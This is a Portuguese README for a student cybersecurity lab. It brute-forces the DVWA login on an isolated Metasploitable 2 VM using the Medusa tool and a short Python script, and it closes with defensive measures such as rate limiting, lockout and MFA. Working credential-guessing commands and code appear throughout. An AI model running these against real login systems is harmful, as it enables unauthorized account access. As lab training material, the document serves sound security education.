# 📌 Visão Geral
Este projeto demonstra, de forma prática e técnica, como ataques de brute force exploram falhas em mecanismos de autenticação web.

O ambiente foi configurado de forma isolada para simular um cenário realista de ataque, com foco em:

* Compreensão do fluxo HTTP de autenticação
* Automação de tentativas de login
* Identificação de falhas de segurança
* Aplicação de conceitos defensivos
  
# ⚠️ Aviso
Este projeto é estritamente educacional. Executar ataques fora de ambientes controlados é ilegal.

# 🎯 Objetivos

* Simular brute force em aplicação web vulnerável
* Entender como ferramentas automatizam requisições HTTP
* Demonstrar vulnerabilidades em autenticação
* Validar impacto da ausência de controles de segurança
* Comparar comportamento sob diferentes níveis de proteção

# 🧪 Arquitetura do Lab
```bash
[ Kali Linux (Atacante) ]
        |
        |  (Rede Host-Only)
        |
[ Metasploitable 2 ]
        └── DVWA (Apache + PHP)

```


# ⚙️ Setup do Ambiente
## 🔍 Descoberta do alvo
  - netdiscover
## 🌐 Acesso ao DVWA
http://<IP_ALVO>/dvwa
- Credenciais padrão:
usuário: admin e senha: password

# 🔧 Configuração

Definir nível de segurança:
DVWA Security → LOW 

# 📂 Criação de Wordlists
## 👤 Usuários

```bash

echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
```
## 🔑 Senhas
```bash
echo -e "123456\nqwerty\npassword\nmsfadmin" > pass.txt
```
## ✅ Validação
```bash
cat users.txt
cat pass.txt
```
# 📡 Análise de Tráfego HTTP
Antes de automatizar o ataque, é necessário entender o comportamento da aplicação.
## 📥 Requisição HTTP 

```bash

POST /dvwa/login.php HTTP/1.1
Host: 192.168.0.10
Content-Type: application/x-www-form-urlencoded

username=admin&password=123456&Login=Login
```
# 🧠 Interpretação técnica

* Método: POST → envio de credenciais
* Payload: application/x-www-form-urlencoded
* Parâmetros:
   - username
   - password
* Resposta contém string previsível em caso de erro: "Login failed"

## 👉 O ataque de brute force consiste basicamente na repetição automatizada dessa requisição, variando os parâmetros dados pela sua wordlist.

#  Execução com Medusa
```bash
medusa -h <IP_ALVO> -U users.txt -P pass.txt -M http \
-m FORM:"/dvwa/login.php:username=^USER^&password=^PASS^:Login failed"
```
## 🧠 Funcionamento Interno do Ataque

1. Gera combinações (usuário × senha)
2. Envia requisições HTTP POST
3. Analisa resposta do servidor
4. Identifica sucesso pela ausência da string de erro

## 📊 Métrica do Ataque
Exemplo:

4 usuários × 4 senhas = 16 tentativas
* Execução paralela (threads) reduz tempo total
* Tempo médio depende de:
* latência da rede
   - processamento do servidor
   - número de threads
# ⚖️ Comparação de Segurança (DVWA)

NÍVEL   | COMPORTAMENTO
:-------| :---
LOW     | Sem proteção → ataque funciona
MEDIUM  | Introduz controle parcial
HIGH    | Proteções efetivas → ataque falha

# 🧠 Análise de Vulnerabilidade
O sucesso do ataque ocorre devido a:
* ❌ Ausência de rate limiting
* ❌ Falta de lockout de conta
* ❌ Respostas previsíveis do servidor
* ❌ Ausência de MFA (Multi-Factor Authentication)

# 🛠️ Implementação Própria (Python)
```bash
import requests

url = "http://192.168.0.10/dvwa/login.php"

users = ["admin", "root"]
passwords = ["123456", "password"]

for user in users:
    for password in passwords:
        data = {
            "username": user,
            "password": password,
            "Login": "Login"
        }

        response = requests.post(url, data=data)

        if "Login failed" not in response.text:
            print(f"[+] Credencial encontrada: {user}:{password}")
```
# 🛡️ Perspectiva Defensiva
Para mitigar esse tipo de ataque, um sistema deve implementar:

* ✅ Rate limiting (limite de tentativas)
* ✅ Account lockout
* ✅ CAPTCHA
* ✅ MFA (2FA)
* ✅ Monitoramento e logging

# 📌 Principais Aprendizados

* Autenticação web é baseada em requisições HTTP previsíveis
* Ataques não dependem da ferramenta, mas da lógica da aplicação
* Pequenas falhas de segurança escalam rapidamente com automação
* Defesa eficiente exige múltiplas camadas
  
# 🚀 Execução Rápida
```bash
# Descobrir alvo
netdiscover

# Criar wordlists
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\nqwerty\npassword\nmsfadmin" > pass.txt

# Rodar ataque
medusa -h <IP_ALVO> -U users.txt -P pass.txt -M http \
-m FORM:"/dvwa/login.php:username=^USER^&password=^PASS^:Login failed"
```
# 👤 Autor

Erick Ferreira
Estudante de Cibersegurança | Foco em Segurança Ofensiva
